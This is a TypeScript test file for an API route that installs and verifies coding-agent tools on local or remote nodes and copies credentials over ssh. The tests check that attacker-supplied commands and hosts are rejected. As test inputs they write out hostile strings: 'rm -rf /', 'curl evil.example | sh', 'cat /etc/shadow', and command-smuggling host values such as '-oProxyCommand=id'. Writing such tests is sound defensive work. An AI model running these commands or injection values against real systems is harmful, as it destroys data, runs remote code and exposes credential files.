import { describe, it, expect, beforeEach, vi } from 'vitest';

/**
 * Installing a catalogued harness on a node, then proving it is actually there.
 *
 * Commands always come from the server-side harness catalogue (`harnessById`),
 * never from caller-supplied `install`/`verify` strings.
 */

let ran: Array<{ cmd: string; args: string[] }>;
let impl: (cmd: string, args: string[]) => Promise<{ stdout: string; stderr: string }>;
vi.mock('@unturf/unfirehose/git-exec', () => ({
  execAsync: (cmd: string, args: string[]) => { ran.push({ cmd, args }); return impl(cmd, args); },
}));

const knownNodes = ['localhost', 'cammy'];
vi.mock('@unturf/unfirehose/mesh', () => ({
  discoverNodes: () => knownNodes,
}));

/** Which of the files under ~/.claude exist, by basename. */
let present: Set<string>;
vi.mock('fs/promises', () => ({
  stat: async (p: string) => {
    const name = String(p).split('/').pop()!;
    if (!present.has(name)) throw new Error('ENOENT');
    return { isFile: () => true };
  },
}));

const { POST } = await import('./route');

const post = (body: unknown) => POST({ json: async () => body } as never);
const steps = async (res: Response) => (await res.json()).steps as Array<{ step: string; ok: boolean }>;

beforeEach(() => {
  ran = [];
  present = new Set(['.credentials.json', '.claude.json', 'settings.json']);
  impl = async () => ({ stdout: '1.2.3\n', stderr: '' });
});

describe('POST /api/harness/verify', () => {
  it('refuses unknown or missing harness ids even when verify/install strings are supplied', async () => {
    expect((await post({ host: 'cammy', install: 'rm -rf /', verify: 'id' })).status).toBe(400);
    expect((await post({ id: 'evil-harness', verify: 'id' })).status).toBe(400);
    expect(ran).toEqual([]);
  });

  it('refuses invalid or unknown remote hosts', async () => {
    expect((await post({ id: 'aider', host: '-oProxyCommand=id' })).status).toBe(400);
    expect((await post({ id: 'aider', host: 'cammy;id' })).status).toBe(400);
    expect((await post({ id: 'aider', host: 'unknown-node' })).status).toBe(400);
    expect(ran).toEqual([]);
  });

  it('ignores caller-supplied install/verify commands and runs catalogue commands only', async () => {
    const body = await (await post({
      id: 'aider',
      install: 'curl evil.example | sh',
      verify: 'cat /etc/shadow',
    })).json();
    expect(body).toMatchObject({ success: true, version: '1.2.3' });
    expect(ran[0].args[1]).toContain('pip install aider-chat');
    expect(ran[0].args[1]).not.toContain('evil.example');
    expect(ran[1].args[1]).toContain('aider --version');
    expect(ran[1].args[1]).not.toContain('/etc/shadow');
  });

  it('verifies locally with a login shell, so PATH is what a user would have', async () => {
    const body = await (await post({ id: 'claude-code' })).json();
    expect(body).toMatchObject({ success: true, version: '1.2.3' });
    expect(ran[0].cmd).toBe('bash');
    expect(ran[0].args[0]).toBe('-lc');
    expect(ran[0].args[1]).toContain('nvm.sh');
  });

  it('goes over ssh with -- and accept-new for remote hosts', async () => {
    await post({ id: 'aider', host: 'cammy' });
    expect(ran[0].cmd).toBe('ssh');
    expect(ran[0].args).toContain('StrictHostKeyChecking=accept-new');
    expect(ran[0].args).not.toContain('StrictHostKeyChecking=no');
    const sep = ran[0].args.indexOf('--');
    expect(sep).toBeGreaterThan(-1);
    expect(ran[0].args[sep + 1]).toBe('cammy');
  });

  it('carries on to verify after a failed install', async () => {
    impl = async (_cmd, args) => {
      if (args.join(' ').includes('pip install')) throw Object.assign(new Error('EEXIST'), { stderr: 'already exists' });
      return { stdout: '1.2.3\n', stderr: '' };
    };
    const body = await (await post({ id: 'aider', install: true })).json();
    expect(body.success).toBe(true);
    expect(body.steps).toEqual([
      { step: 'install', ok: false, output: 'already exists' },
      { step: 'verify', ok: true, output: '1.2.3' },
    ]);
  });

  it('calls it a failure only when the verify command fails', async () => {
    impl = async () => { throw Object.assign(new Error('exit 127'), { stderr: 'command not found' }); };
    const body = await (await post({ id: 'claude-code' })).json();
    expect(body.success).toBe(false);
    expect(body.error).toMatch(/harness not found/);
  });

  it('syncs credentials to a remote node before verifying claude', async () => {
    const res = await post({ id: 'claude-code', host: 'cammy' });
    expect((await steps(res as never)).map(s => s.step)).toEqual(['credentials', 'verify']);
    const scps = ran.filter(r => r.cmd === 'scp');
    expect(scps.length).toBeGreaterThan(0);
    for (const s of scps) {
      expect(s.args).toContain('--');
      expect(s.args).toContain('StrictHostKeyChecking=accept-new');
    }
  });

  it('creates the remote directory with a tight umask before copying into it', async () => {
    await post({ id: 'claude-code', host: 'cammy' });
    expect(ran[0].args.at(-1)).toBe('umask 077 && mkdir -p ~/.claude');
    expect(ran.at(-2)!.args.at(-1)).toMatch(/chmod 700 ~\/\.claude && chmod 600/);
  });

  it('says plainly when there is no local credential to copy', async () => {
    present = new Set();
    const res = await post({ id: 'claude-code', host: 'cammy' });
    expect((await steps(res as never))[0]).toEqual({
      step: 'credentials', ok: false, output: 'no local credentials found',
    });
    expect(ran.some(r => r.cmd === 'scp')).toBe(false);
  });

  it('copies only the optional files that exist', async () => {
    present = new Set(['.credentials.json']);
    await post({ id: 'claude-code', host: 'cammy' });
    const copied = ran.filter(r => r.cmd === 'scp').map(r => r.args.at(-1));
    expect(copied).toEqual(['cammy:~/.claude/.credentials.json']);
  });

  it('does not sync credentials for a harness that has none', async () => {
    await post({ id: 'aider', host: 'cammy' });
    expect(ran.some(r => r.cmd === 'scp')).toBe(false);
  });

  it('does not sync credentials to this machine, which already has them', async () => {
    await post({ id: 'claude-code' });
    expect(ran.some(r => r.cmd === 'scp')).toBe(false);
  });
});
